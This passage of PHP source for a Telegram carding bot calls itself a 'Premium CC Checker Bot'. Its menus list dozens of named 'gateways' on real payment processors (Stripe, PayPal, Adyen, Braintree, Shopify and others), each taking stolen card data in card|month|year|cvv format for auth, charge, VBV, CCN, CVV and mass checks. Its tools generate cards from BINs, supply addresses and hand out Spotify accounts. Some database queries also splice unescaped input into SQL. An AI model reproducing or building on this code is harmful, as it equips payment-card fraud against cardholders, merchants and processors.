            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }



#gater charget 
if ($cdata2 == "gcharg"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'tpgate'],
            ['text' => 'Next', 'callback_data' => 'cchae2'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];
        


$freecommands = urlencode(traducir("<b>Commands: >_$-Charged! Gateways = Page: (1/6)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Lazarus","zs","Free User","Stripe")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Dreyfus","dr","Premium","Paypal")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Mons","ms","Premium", "Adyen")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Braintre","br","Free User","Braintre")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Citlalli","ct","Premium","Shopify+B3")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("ShBraintre","sf","Premium","Shopify+B3")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }



// ================ MASS =======================
if ($cdata2 == "mass"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool'],
            ['text' => 'Back', 'callback_data' => 'tpgate']
           
        ]
        ]];


$freecommands = urlencode(traducir("<b>Commands: >_$-MassChk! Gateways = Page: (1/1)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Mass1","mass1","Creditos","Sh")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Mass2","mass2","Creditos","Sh")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Mass3","mass3","Creditos","Payeezy")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }

// ============================================


if ($cdata2 == "cchae2"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}

$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'gcharg'],
             ['text' => 'Next', 'callback_data' => 'cchae3'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];
        


$freecommands = urlencode(traducir("<b>Commands: >_$-Charged! Gateways = Page: (2/6)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Paypal","pp","Free User","Paypal")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Shopify","shp","Free User","Shopify Auth")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Isola","iz","Premium","Payflow")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Goblin","gb","Premium","UnkNown")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Poseidón","ps","Premium","Spreedly")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }


if ($cdata2 == "cchae3"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'cchae2'],
             ['text' => 'Next', 'callback_data' => 'charged4'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];


$freecommands = urlencode(traducir("<b>Commands: >_$-Charged! Gateways = Page: (3/6)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Yiris","ys","Premium","BluePay")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Rita","rt","Premium","Bolt")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Alexa","ax","Premium","Zuora")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Lytos","ly","Premium","Square Avs")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Samael","sm","Premium","Shopify")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }
   
   


if ($cdata2 == "charged6"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
       $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'charged5'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];


$freecommands = urlencode(traducir("<b>Commands: >_$-Charged! Gateways = Page: (6/6)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Adriana","adr","Premium","Braintre")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Soldier","sd","Premium","Square Avs")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Zara","za","Premium","Adyen")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Mercado Pago","mp","Premium","Mercado Pago")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Roxy","rx","Premium","Shopify + braintree")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }
        
if ($cdata2 == "charged5"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}

$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'charged4'],
             ['text' => 'Next', 'callback_data' => 'charged6'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];


$freecommands = urlencode(traducir("<b>Commands: >_$-Charged! Gateways = Page: (5/6)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Deimos","dm","Premium","Shopify")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Estrella","es","Premium","square")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Payflow","pw","Premium","Payflow")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Reality","rl","Premium","Braintre")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Inumaki","inu","Premium","Braintre Auth")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }
        
        
if ($cdata2 == "charged4"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
        
            $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'cchae3'],
             ['text' => 'Next', 'callback_data' => 'charged5'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];


$freecommands = urlencode(traducir("<b>Commands: >_$-Charged! Gateways = Page: (4/6)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Wolf","wf","Premium","Square Avs")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Never","ne","Premium","Payflow + AVS")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Undeer","ew","Premium","Payflow PRO")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Stranger","st","Premium","Payflow")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Noelle","nl","Premium","Charged AVS")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }
        
        

        
    
$b3d = StuGta('B3D');
if ($cdata2 == "Vbv"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'tpgate'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];


$freecommands = urlencode(traducir("<b>Commands: >_$-VBV! Gateways = Page: (1/1)
━ • ━━━━━━━━━━ • ━
".gaterfrom("VBV","vbv","Free User","3D Braintre")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }




function razon($Gaterr){
            global $roles;
            $veripremium = "SELECT razon FROM gateroff WHERE Gater='$Gaterr'";
            $res = pg_query($roles, $veripremium);
            if (pg_num_rows($res) != 0) {
                while ($fila = pg_fetch_array($res)) {
                    return $fila['razon'];
                }
            }else{
                #logsummary("ERROR");
                return False;
            }
        }

function fecha($Gaterr){
            global $roles;
            $veripremium = "SELECT date FROM gateroff WHERE Gater='$Gaterr'";
            $res = pg_query($roles, $veripremium);
            if (pg_num_rows($res) != 0) {
                while ($fila = pg_fetch_array($res)) {
                    return $fila['date'];
            }
        }else{
                #logsummary("ERROR");
                return False;
            }
        }



function GtCCN($gatewayAuth,$comando,$type,$pasarela) {
    $gaterResult = Gater($comando);
    $Razonn = razon($comando);
    $data = fecha($comando);
    if ($gaterResult == $comando) {
        return "<b>Name: <code>$gatewayAuth</code> | Pasarela: <code>$pasarela</code>
Format: <code>$$comando card|month|year|cvv</code>
Plan: <code>Premium - Requires Credits</code> | Status: <code>Mant! ⚠️</code>
Review: <code>$Razonn | $data</code>
</b>";
    } else {
        return "<b>Name: <code>$gatewayAuth</code> | Pasarela: <code>$pasarela</code>
Format: <code>$$comando card|month|year|cvv</code>
Plan: <code>Premium - Requires Credits</code> | Status: <code>ON! ✅</code>
Review: <code>None!</code>
</b>";
    }
}

function GtCCNMass($gatewayAuth,$comando,$pasarela) {
    $gaterResult = Gater($comando);
    $Razonn = razon($comando);
    $data = fecha($comando);
    if ($gaterResult == $comando) {
        return "<b>Name: <code>$gatewayAuth</code> | Pasarela: <code>$pasarela</code>
Format: <code>$$comando card|month|year|cvv</code>
Plan: <code>Premium - Requires Credits</code> | Status: <code>Mant! ⚠️</code>
Review: <code>$Razonn | $data</code></b>";
    } else {
        return "<b>Name: <code>$gatewayAuth</code> | Pasarela: <code>$pasarela</code>
Format: <code>$$comando card|month|year|cvv</code>
Plan: <code>Premium - Requires Credits</code> | Status: <code>ON! ✅</code>
Review: <code>None!</code>
</b>";
    }
}


#CCN CHARGED
if ($cdata2 == "cchargs"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}

        
            $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'tpgate'],
            ['text' => '«Tools»', 'callback_data' => 'tool']
           
           
        ]
        ]];
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

$freecommands = urlencode(traducir("<b>Commands: >_$-CCN! Gateways = Page: (1/1)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Pazzezy","pz","Creditos","Pazzezy")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Krispy","kr","Creditos","Pazzezy")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Queen","qn","Creditos","Pazzezy")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Kali","kl","Premium","Adyen")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
}  


        
        
#Gater tipos #
if ($cdata2 == "CvvChage"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}
    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => 'Back', 'callback_data' => 'tpgate'],
            ['text' => '«'.traducir("tools",$idioma_cambiar).'»', 'callback_data' => 'tool']
           
           
        ]
        ]];



    $freecommands = urlencode(traducir("<b>Commands: >_$-CVV! Gateways = Page: (1/1)
━ • ━━━━━━━━━━ • ━
".gaterfrom("Kindom","kd","Premium","Payflow Pro")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Lwvi","lw","Premium","Paypal Avs")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Telcel","tc","Premium","Telcel MX")."
━ • ━━━━━━━━━━ • ━
".gaterfrom("Tang","tg","Premium","Conekta MX")."
━ • ━━━━━━━━━━ • ━</b>",$idioma_cambiar));
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }

if ($cdata2 == "tpgate"){
if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
    $response = "Access denied, use your own buttons";
    answerCallbackQuery($queryId, $response, true);
    exit;
}    

 $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => "🔥 Auth", 'callback_data' => "auth"],
            ['text' => "💰 Charged", 'callback_data' => "gcharg"],
            ['text' => "🔐 VBV", 'callback_data' => "Vbv"],
        ],
        [
            ['text' => "📦 Mass Check", 'callback_data' => "mass"],
            ['text' => "🔶 CCN", 'callback_data' => "cchargs"],
            ['text' => "💳 CVV", 'callback_data' => "CvvChage"],
        ],
        [
            ['text' => "🛠️ Tools", 'callback_data' => "tool"],
            ['text' => "🏠 Menú", 'callback_data' => "return"],
        ],
    ],
    'resize_keyboard' => true
];

$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

$gate_result = @pg_query($roles, "SELECT status FROM gater_status");
$onlineCount = 0;
$offlineCount = 0;

if ($gate_result) {
    while ($dato = pg_fetch_assoc($gate_result)) {
        if ($dato['status'] == 'OFF') {
            $offlineCount++;
        } elseif ($dato['status'] == 'ONLINE') {
            $onlineCount++;
        }
    }
}

$freecommands = urlencode("<b>
╔══════════════════════════════╗
║      ⚡ 𝐆𝐀𝐓𝐄𝐖𝐀𝐘𝐒 ⚡      
╠══════════════════════════════╣
║  ✅ Online: <code>$onlineCount</code>
║  ⚠️ Mantenimiento: <code>$offlineCount</code>
╠══════════════════════════════╣
║  Selecciona una categoría
╚══════════════════════════════╝</b>");
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }

#ENd #

if ($cdata2 == "showcmds"){
if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
    $response = "Access denied, use your own buttons";
    answerCallbackQuery($queryId, $response, true);
    exit;
}

$keyboard = ['inline_keyboard'=>[
     [
        ['text'=>'⚡ Gateway','callback_data'=>"tpgate"],
        ['text'=> '🛠️ Tools','callback_data'=>"tool"]
     ],
     [
        ['text'=>'👤 Mi Perfil','callback_data'=>"myprofile"],
        ['text'=>"🌐 Idioma",'callback_data'=>"Language"]
     ],
     [
        ['text' => '📢 Canal', 'url' => 'https://t.me/+GlywyMVHJbMzYzgx'],
        ['text' => '👺 Grupo', 'url' => 'https://t.me/+nRc3oRuMWLMxNzkx']
     ]
],'resize_keyboard'=>true];

$gd_result = @pg_query($roles, "SELECT COUNT(*) as total FROM gater_status");
$gd = 0;
if ($gd_result) {
    $row = pg_fetch_assoc($gd_result);
    $gd = $row['total'] ?? 0;
}

$freecommands = urlencode("<b>
╔══════════════════════════════╗
║      👺 𝐉𝐑𝐔𝐌𝐀 𝐂𝐇𝐊 𝐁𝐎𝐓 👺      
╠══════════════════════════════╣
║  🔥 Premium CC Checker Bot
║  ⚡ Fast & Reliable Gates
║  💎 Multiple Payment Gateways
╠══════════════════════════════╣
║  📊 Gateways: <code>$gd</code>
║  👋 Usa los botones para navegar
╚══════════════════════════════╝</b>");
$free = json_encode($keyboard);
        file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
}

if ($cdata2 == "return"){
if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
    $response = "Access denied, use your own buttons";
    answerCallbackQuery($queryId, $response, true);
    exit;
}    

$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

$keyboard = ['inline_keyboard'=>[
     [
        ['text'=>'⚡ Gateway','callback_data'=>"tpgate"],
        ['text'=> '🛠️ Tools','callback_data'=>"tool"]
     ],
     [
        ['text'=>'👤 Mi Perfil','callback_data'=>"myprofile"],
        ['text'=>"🌐 Idioma",'callback_data'=>"Language"]
     ],
     [
        ['text' => '📢 Canal', 'url' => 'https://t.me/+GlywyMVHJbMzYzgx'],
        ['text' => '👺 Grupo', 'url' => 'https://t.me/+nRc3oRuMWLMxNzkx']
     ]
],'resize_keyboard'=>true];

$gd_result = @pg_query($roles, "SELECT COUNT(*) as total FROM gater_status");
$gd = 0;
if ($gd_result) {
    $row = pg_fetch_assoc($gd_result);
    $gd = $row['total'] ?? 0;
}

$freecommands = urlencode("<b>
╔══════════════════════════════╗
║      👺 𝐉𝐑𝐔𝐌𝐀 𝐂𝐇𝐊 𝐁𝐎𝐓 👺      
╠══════════════════════════════╣
║  🔥 Premium CC Checker Bot
║  ⚡ Fast & Reliable Gates
║  💎 Multiple Payment Gateways
╠══════════════════════════════╣
║  📊 Gateways: <code>$gd</code>
║  👋 Usa los botones para navegar
╚══════════════════════════════╝</b>");
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
        }
#Tool
if ($cdata2 == "tool"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}

    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => '📍 Address', 'callback_data' => 'addr_info'],
            ['text' => '🔍 BIN Info', 'callback_data' => 'bin_info'],
        ],
        [
            ['text' => '📇 Generador', 'callback_data' => 'gen_info'],
            ['text' => '📦 Extra', 'callback_data' => 'extra_info'],
        ],
        [
            ['text' => '◀️ Atrás', 'callback_data' => 'return'],
            ['text' => '➡️ Siguiente', 'callback_data' => 'tool2'],
        ],
        [
            ['text' => '⚡ Gateway', 'callback_data' => 'tpgate']
        ]
    ]];
        
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

$freecommands = urlencode("<b>
╔══════════════════════════════╗
║      🛠️ 𝐇𝐄𝐑𝐑𝐀𝐌𝐈𝐄𝐍𝐓𝐀𝐒 🛠️      
╠══════════════════════════════╣
║  📍 <code>/addr US</code> → Direcciones
║  🌍 <code>/country</code> → Lista países
║  🔍 <code>/bin 456789</code> → Info BIN
║  📇 <code>/gen 456789</code> → Generar CCs
║  📦 <code>/extra bin</code> → Extras
╠══════════════════════════════╣
║  📄 Página 1/2
╚══════════════════════════════╝</b>");
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }

}
if ($cdata2 == "tool2"){
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied, use your own buttons";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
            
$userIdForLang = $queryOriginId ?? $queryUserId;
$idioma_cambiar = trim(IdiomaUser($userIdForLang));
if(empty($idioma_cambiar)){
  $idioma_cambiar = 'en';
}

    $keyboard = [
    'inline_keyboard' => [
        [
            ['text' => '🎵 Spotify', 'callback_data' => 'spotify_info'],
            ['text' => '💳 CC Random', 'callback_data' => 'cc_info'],
        ],
        [
            ['text' => '🌐 Traductor', 'callback_data' => 'trad_info'],
            ['text' => '📧 Mail Gen', 'callback_data' => 'mail_info'],
        ],
        [
            ['text' => '◀️ Atrás', 'callback_data' => 'tool'],
            ['text' => '⚡ Gateway', 'callback_data' => 'tpgate'],
        ]
    ]];

$freecommands = urlencode("<b>
╔══════════════════════════════╗
║      🛠️ 𝐇𝐄𝐑𝐑𝐀𝐌𝐈𝐄𝐍𝐓𝐀𝐒 🛠️      
╠══════════════════════════════╣
║  🎵 <code>/spotify</code> → Cuentas Spotify
║  💳 <code>/cc</code> → Tarjeta aleatoria
║  🌐 <code>/trad es Hello</code> → Traductor
║  📧 <code>/mail</code> → Generar correos
╠══════════════════════════════╣
║  📄 Página 2/2
╚══════════════════════════════╝</b>");
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }

}


if ($cdata2 == "Language"){ 
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied";
        answerCallbackQuery($queryId, $response, true);
        exit;
}

$keyboard = [
        'inline_keyboard' => [
            [
                ['text' => '🇪🇸 Español', 'callback_data' => 'es'],
                ['text' => '🇺🇸 English', 'callback_data' => 'en'],
            ],
            [
                ['text' => '🇷🇺 Русский', 'callback_data' => 'ru'],
                ['text' => '🇧🇷 Português', 'callback_data' => 'pt'],
            ],
            [
            ['text' => '◀️ Volver', 'callback_data' => 'return'],
            ],
        ]
    ];
$freecommands = urlencode("<b>
╔══════════════════════════════╗
║      🌐 𝐈𝐃𝐈𝐎𝐌𝐀 🌐      
╠══════════════════════════════╣
║  Selecciona tu idioma preferido
║  
║  🇪🇸 🇺🇸 🇷🇺 🇧🇷
╚══════════════════════════════╝</b>");
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
}

if ($cdata2 == "myprofile"){ 
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "Access denied";
        answerCallbackQuery($queryId, $response, true);
        exit;
    }
    
    $userInfo = getUserInfo($queryUserId);
    $role = $userInfo['role'] ?? 'Free';
    $apodo = $userInfo['apodo'] ?? '';
    $premiumExpires = '';
    $premiumStatus = '🔴 Inactive';
    
    if (!empty($userInfo['premium_expires'])) {
        $expireTime = (int)$userInfo['premium_expires'];
        $currentTime = time();
        if ($expireTime > $currentTime) {
            $timeRemaining = $expireTime - $currentTime;
            $days = floor($timeRemaining / 86400);
            $hours = floor(($timeRemaining % 86400) / 3600);
            $minutes = floor(($timeRemaining % 3600) / 60);
            
            $timeText = '';
            if ($days > 0) $timeText .= "{$days}d ";
